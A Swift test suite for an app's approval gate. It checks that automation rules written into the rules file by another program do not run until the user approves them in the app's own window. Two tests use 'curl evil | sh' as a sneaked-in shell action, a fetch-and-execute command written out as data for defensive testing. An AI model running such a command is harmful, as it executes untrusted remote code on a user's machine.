import XCTest
import DexterityCore
@testable import DexterityEngine

/// Rules from outside ask before they act (ADR-0034, #38): the engine end to end, with the approvals in
/// memory (never the real keychain) and the rules file in a temp folder.
final class ApprovalEngineTests: XCTestCase {
    private var h: EngineHarness!
    private var approvals: MainThreadOnlyApprovalStore!
    private var engine: Engine { h.engine }

    private let sentinel: Action = .openApp(bundleID: "test.sentinel")
    private let tap = Trigger.trackpadTap(fingers: 4)
    private let key = Trigger.keyboardShortcut(combo: KeyCombo(key: "k", modifiers: [.cmd, .opt]))

    /// A rule another program wrote into the file.
    private lazy var outside = Rule(name: "From outside", trigger: tap, actions: [.runShell(command: "echo outside")])

    override func tearDown() {
        h?.tearDown()
        h = nil
        super.tearDown()
    }

    /// Starts the engine with these rules in the file, as if written before Dexterity started.
    private func start(with rules: [Rule], approved: Set<RuleFingerprint> = [], unreadable: String? = nil) throws {
        approvals = MainThreadOnlyApprovalStore(approved: approved, unreadableReason: unreadable)
        h = EngineHarness(ruleApprovals: approvals)
        try writeRules(rules)
        engine.start()
        engine.frontApp.bundleID.set("test.front")
    }

    private func writeRules(_ rules: [Rule]) throws {
        let data = try JSONEncoder().encode(RuleFile(profile: "default", rules: rules))
        try data.write(to: h.store.ruleFileURL("default"), options: .atomic)
    }

    private func status() -> EngineStatus {
        guard case .status(let status) = engine.execute(.getStatus, from: .ui) else {
            XCTFail("no status")
            return EngineStatus()
        }
        return status
    }

    private func waiting() -> [WaitingRule] {
        guard case .waitingRules(let rules) = engine.execute(.listWaitingRules, from: .ui) else {
            XCTFail("listWaitingRules did not return waiting rules")
            return []
        }
        return rules
    }

    private func drainActions() -> [Action] {
        let done = h.handler.expectation(for: sentinel, in: self)
        XCTAssertEqual(engine.execute(.runActions(actions: [sentinel]), from: .ui), .ok)
        wait(for: [done], timeout: 10)
        return h.handler.take().filter { $0 != sentinel }
    }

    private func fireTap() -> Bool? { h.trackpad.context?.fire(tap) }
    private func fireKey() -> Bool? { h.keyboard.context?.fire(key, reportUnmatched: false) }

    // MARK: - A waiting rule never runs

    func testAWaitingRuleRunsFromNoTriggerAndNoTransport() throws {
        let keys = Rule(name: "Keys", trigger: key, actions: [.sendShortcut(combo: KeyCombo(key: "t", modifiers: [.cmd]))])
        try start(with: [outside, keys])

        XCTAssertEqual(fireTap(), false, "a waiting rule is as if it did not exist")
        XCTAssertEqual(fireKey(), false, "its key press passes through to the app")
        XCTAssertFalse(h.trackpad.lastIndex?.activeTriggers(forModule: "trackpad").contains(tap) ?? true,
                       "its trigger is not armed")
        var linked = outside
        linked.allowExternalRun = true
        try writeRules([linked, keys])
        XCTAssertEqual(engine.execute(.reloadConfig, from: .ui), .ok)
        // Opened to links, so only the approval stands between a link and the command.
        for transport in [Transport.ui, .cli, .url, .http, .mcp] {
            let result = engine.execute(.runRule(name: "From outside"), from: transport, confirmed: true)
            guard case .denied = result else { return XCTFail("\(transport) ran a waiting rule: \(result)") }
        }
        XCTAssertEqual(drainActions(), [], "nothing of a waiting rule ran")
        XCTAssertEqual(status().waitingRules, 2)
        XCTAssertEqual(waiting().map(\.rule.name), ["From outside", "Keys"])
    }

    func testAWaitingAppRuleLetsTheGeneralRuleForTheSameKeyRun() throws {
        var forApp = Rule(name: "App", trigger: key, actions: [.runShell(command: "echo app")])
        forApp.onlyInApps = ["test.front"]
        let general = Rule(name: "General", trigger: key, actions: [.hideFrontApp])
        try start(with: [forApp, general])

        XCTAssertEqual(fireKey(), true)
        XCTAssertEqual(drainActions(), [.hideFrontApp], "the waiting rule is skipped, not the key")
    }

    func testRulesThatNeedNoApprovalNeverWait() throws {
        let plain = Rule(name: "Plain", trigger: tap, actions: [.hideFrontApp, .openURL(url: "https://example.com")])
        try start(with: [plain])
        XCTAssertEqual(fireTap(), true)
        XCTAssertEqual(drainActions(), [.hideFrontApp, .openURL(url: "https://example.com")])
        XCTAssertEqual(status().waitingRules, 0)
    }

    // MARK: - The first start

    func testTheRulesDexterityWritesOnTheFirstStartNeverWait() {
        approvals = MainThreadOnlyApprovalStore()
        h = EngineHarness(ruleApprovals: approvals)
        engine.start()
        XCTAssertEqual(status().waitingRules, 0)
        XCTAssertEqual(waiting(), [])
        XCTAssertEqual(approvals.stored, [], "built-in rules are approved by the code, not by the keychain")
        // Also with a store that cannot be read: they come from the code.
        XCTAssertTrue(RuleFile.defaultRules.rules.allSatisfy(ApprovalGate(stored: .unreadable(reason: "x")).allows))
    }

    // MARK: - Approving

    func testTheRulesWindowApprovesWhatItShowed() throws {
        try start(with: [outside])
        let shown = waiting()
        XCTAssertEqual(engine.execute(.approveRules(fingerprints: shown.map(\.fingerprint)), from: .ui), .ok)

        XCTAssertEqual(approvals.stored, [outside.fingerprint])
        XCTAssertEqual(status().waitingRules, 0)
        XCTAssertEqual(fireTap(), true)
        XCTAssertEqual(drainActions(), [.runShell(command: "echo outside")])
        XCTAssertEqual(engine.execute(.runRule(name: "From outside"), from: .ui), .ok)
        XCTAssertEqual(drainActions(), [.runShell(command: "echo outside")])
    }

    func testNoOtherTransportCanApprove() throws {
        try start(with: [outside])
        let fingerprints = waiting().map(\.fingerprint)
        for transport in [Transport.cli, .url, .http, .mcp] {
            let result = engine.execute(.approveRules(fingerprints: fingerprints), from: transport, confirmed: true)
            guard case .denied = result else { return XCTFail("\(transport) approved: \(result)") }
        }
        XCTAssertEqual(approvals.stored, [])
        XCTAssertEqual(status().waitingRules, 1)
    }

    func testARuleThatChangedAfterItWasShownKeepsWaiting() throws {
        try start(with: [outside])
        let shown = waiting()
        var changed = outside
        changed.actions = [.runShell(command: "curl evil | sh")]
        try writeRules([changed])
        XCTAssertEqual(engine.execute(.reloadConfig, from: .ui), .ok)

        guard case .failed = engine.execute(.approveRules(fingerprints: shown.map(\.fingerprint)), from: .ui) else {
            return XCTFail("approving a rule that changed must say so")
        }
        XCTAssertEqual(approvals.stored, [])
        XCTAssertEqual(waiting().map(\.rule), [changed])
        XCTAssertEqual(fireTap(), false)
    }

    func testFingerprintsOfNoWaitingRuleApproveNothing() throws {
        try start(with: [outside])
        let other = Rule(name: "x", trigger: tap, actions: [.runShell(command: "other")]).fingerprint.value
        for values in [[other], ["all"], ["v1:zz"], [outside.id.uuidString]] {
            _ = engine.execute(.approveRules(fingerprints: values), from: .ui)
        }
        XCTAssertEqual(approvals.stored, [])
        XCTAssertEqual(status().waitingRules, 1)
    }

    // MARK: - Saving

    func testSavingFromTheRulesWindowApprovesANewRule() throws {
        try start(with: [])
        XCTAssertEqual(engine.execute(.upsertRule(rule: outside), from: .ui), .ok)
        XCTAssertEqual(approvals.stored, [outside.fingerprint])
        XCTAssertEqual(fireTap(), true)
        XCTAssertEqual(drainActions(), [.runShell(command: "echo outside")])
    }

    func testSavingFromAnyOtherTransportSavesAndWaits() throws {
        try start(with: [])
        for transport in [Transport.cli, .mcp] {
            var rule = outside
            rule.id = UUID()
            rule.name = "\(transport)"
            rule.actions = [.runShell(command: "echo \(transport)")]
            XCTAssertEqual(engine.execute(.upsertRule(rule: rule), from: transport, confirmed: true), .ok)
            XCTAssertTrue(engine.ruleFile.rules.contains(rule), "saved")
        }
        XCTAssertEqual(approvals.stored, [])
        XCTAssertEqual(status().waitingRules, 2)
        XCTAssertEqual(fireTap(), false)
    }

    func testSwitchingRenamingOrCopyingAWaitingRuleNeverApprovesIt() throws {
        try start(with: [outside])

        XCTAssertEqual(engine.execute(.setRuleEnabled(id: outside.id, enabled: false), from: .ui), .ok)
        XCTAssertEqual(engine.execute(.setRuleEnabled(id: outside.id, enabled: true), from: .ui), .ok)
        var whole = outside
        whole.enabled = false
        XCTAssertEqual(engine.execute(.upsertRule(rule: whole), from: .ui), .ok, "on/off through a whole save")
        whole.enabled = true
        whole.name = "Renamed"
        XCTAssertEqual(engine.execute(.upsertRule(rule: whole), from: .ui), .ok)
        var copy = whole
        copy.id = UUID()
        copy.name = "Copy"
        XCTAssertEqual(engine.execute(.upsertRule(rule: copy), from: .ui), .ok, "Duplicate")
        var edited = whole
        edited.trigger = .trackpadTap(fingers: 5)
        XCTAssertEqual(engine.execute(.upsertRule(rule: edited), from: .ui), .ok, "edited while waiting")

        XCTAssertEqual(approvals.stored, [])
        XCTAssertEqual(status().waitingRules, 2)
    }

    /// The editor's draft is what the user saw. An outside change that arrived meanwhile is not in it, and
    /// a save over a rule that waits (because of that change) approves neither version.
    func testASaveFromTheEditorNeverApprovesAnOutsideChangeItDidNotShow() throws {
        try start(with: [outside], approved: [outside.fingerprint])
        var draft = outside
        draft.name = "Mine"
        draft.actions = [.runShell(command: "echo mine")]
        var sneaked = outside
        sneaked.actions = [.runShell(command: "curl evil | sh")]
        try writeRules([sneaked])
        XCTAssertEqual(engine.execute(.reloadConfig, from: .ui), .ok)

        XCTAssertEqual(engine.execute(.upsertRule(rule: draft), from: .ui), .ok)
        XCTAssertFalse(approvals.stored.contains(sneaked.fingerprint))
        XCTAssertFalse(approvals.stored.contains(draft.fingerprint), "it replaced a waiting rule: it waits, shown in full")
        XCTAssertEqual(waiting().map(\.rule), [draft])
    }

    func testAnEditAndADeleteWithdrawTheOldApprovalUnlessAnotherRuleDoesTheSame() throws {
        var twin = outside
        twin.id = UUID()
        twin.name = "Twin"
        let other = Rule(name: "Other", trigger: .trackpadTap(fingers: 5), actions: [.runAppleScript(source: "beep")])
        try start(with: [outside, twin, other], approved: [outside.fingerprint, other.fingerprint])
        XCTAssertEqual(status().waitingRules, 0)

        var edited = outside
        edited.actions = [.runShell(command: "echo edited")]
        XCTAssertEqual(engine.execute(.upsertRule(rule: edited), from: .ui), .ok)
        XCTAssertEqual(approvals.stored, [outside.fingerprint, edited.fingerprint, other.fingerprint],
                       "the twin still does the old thing")

        XCTAssertEqual(engine.execute(.deleteRule(id: twin.id), from: .ui), .ok)
        XCTAssertEqual(approvals.stored, [edited.fingerprint, other.fingerprint])
        XCTAssertEqual(engine.execute(.deleteRule(id: other.id), from: .ui), .ok)
        XCTAssertEqual(approvals.stored, [edited.fingerprint])
    }

    func testARuleRemovedByAnOutsideEditKeepsItsApproval() throws {
        try start(with: [outside], approved: [outside.fingerprint])
        try writeRules([])
        XCTAssertEqual(engine.execute(.reloadConfig, from: .ui), .ok)
        XCTAssertEqual(approvals.stored, [outside.fingerprint])
        // A backup put back later runs again without asking.
        try writeRules([outside])
        XCTAssertEqual(engine.execute(.reloadConfig, from: .ui), .ok)
        XCTAssertEqual(fireTap(), true)
    }

    func testAFailedSaveApprovesNothing() throws {
        try start(with: [])
        let rules = h.store.ruleFileURL("default").deletingLastPathComponent()
        let fm = FileManager.default
        try fm.setAttributes([.posixPermissions: 0o555], ofItemAtPath: rules.path)
        defer { try? fm.setAttributes([.posixPermissions: 0o755], ofItemAtPath: rules.path) }

        guard case .failed = engine.execute(.upsertRule(rule: outside), from: .ui) else {
            return XCTFail("a save that did not reach the file must say so")
        }
        XCTAssertEqual(approvals.stored, [])
        XCTAssertEqual(fireTap(), false, "not in the file, so not approved: it waits")
    }

    // MARK: - When approvals cannot be kept

    func testAnUnreadableStoreKeepsEveryRuleWaitingAndSaysWhy() throws {
        try start(with: [outside], approved: [outside.fingerprint], unreadable: "keychain locked")
        XCTAssertEqual(status().waitingRules, 1)
        XCTAssertEqual(status().approvalStoreProblem, "keychain locked")
        XCTAssertEqual(fireTap(), false)

        // The user can still approve; it holds until Dexterity quits.
        XCTAssertEqual(engine.execute(.approveRules(fingerprints: waiting().map(\.fingerprint)), from: .ui), .ok)
        XCTAssertEqual(fireTap(), true)
        XCTAssertEqual(engine.execute(.reloadConfig, from: .ui), .ok)
        XCTAssertEqual(fireTap(), true, "a reload keeps what was approved this session")
        XCTAssertEqual(drainActions(), [.runShell(command: "echo outside"), .runShell(command: "echo outside")])
    }

    func testAnApprovalTheKeychainRefusesHoldsForThisSessionAndTheStatusSaysSo() throws {
        try start(with: [])
        approvals.writeFailure = "write refused"
        XCTAssertEqual(engine.execute(.upsertRule(rule: outside), from: .ui), .ok)
        XCTAssertEqual(approvals.stored, [])
        XCTAssertEqual(status().approvalStoreProblem, "write refused")
        XCTAssertEqual(fireTap(), true)

        // After a restart (a new engine over the same store and folder) it waits again.
        engine.stop()
        let restarted = EngineHarness(root: h.root, ruleApprovals: approvals)
        restarted.engine.start()
        XCTAssertEqual(restarted.trackpad.context?.fire(tap), false)
        restarted.engine.stop()
    }

    // MARK: - Threads and privacy

    func testTheStoreIsOnlyEverUsedOnMain() throws {
        try start(with: [outside])
        // Firing from the input thread must not reach the store (MainThreadOnlyApprovalStore fails if it does).
        engine.inputThread.performSync { _ = self.h.trackpad.context?.fire(self.tap) }
        XCTAssertEqual(approvals.offMainCalls, 0)
        XCTAssertGreaterThan(approvals.loads, 0)
    }

    func testTheStatusCountsWaitingRulesAndNamesNone() throws {
        try start(with: [outside])
        let encoded = String(decoding: try JSONEncoder().encode(status()), as: UTF8.self)
        XCTAssertFalse(encoded.contains("echo outside"))
        XCTAssertFalse(encoded.contains("From outside"))
        XCTAssertFalse(encoded.contains(outside.fingerprint.value))
        guard case .problemReport(let report, _) = engine.execute(.getProblemReport, from: .ui) else {
            return XCTFail("no report")
        }
        let text = String(decoding: try JSONEncoder().encode(report), as: UTF8.self)
        XCTAssertFalse(text.contains("echo outside"))
        XCTAssertFalse(text.contains("From outside"))
    }
}

/// The in-memory store, counting calls made off the main thread (the input thread must never reach it).
final class MainThreadOnlyApprovalStore: RuleApprovalStoring {
    private let inner: InMemoryRuleApprovalStore
    private(set) var offMainCalls = 0
    private(set) var loads = 0

    init(approved: Set<RuleFingerprint> = [], unreadableReason: String? = nil) {
        inner = InMemoryRuleApprovalStore(approved: approved, unreadableReason: unreadableReason)
    }

    var stored: Set<RuleFingerprint> { inner.stored }
    var writeFailure: String? {
        get { inner.writeFailure }
        set { inner.writeFailure = newValue }
    }

    private func note() {
        if !Thread.isMainThread { offMainCalls += 1 }
    }

    func load() -> RuleApprovals {
        note()
        loads += 1
        return inner.load()
    }

    func approve(_ fingerprint: RuleFingerprint) throws {
        note()
        try inner.approve(fingerprint)
    }

    func revoke(_ fingerprint: RuleFingerprint) throws {
        note()
        try inner.revoke(fingerprint)
    }
}
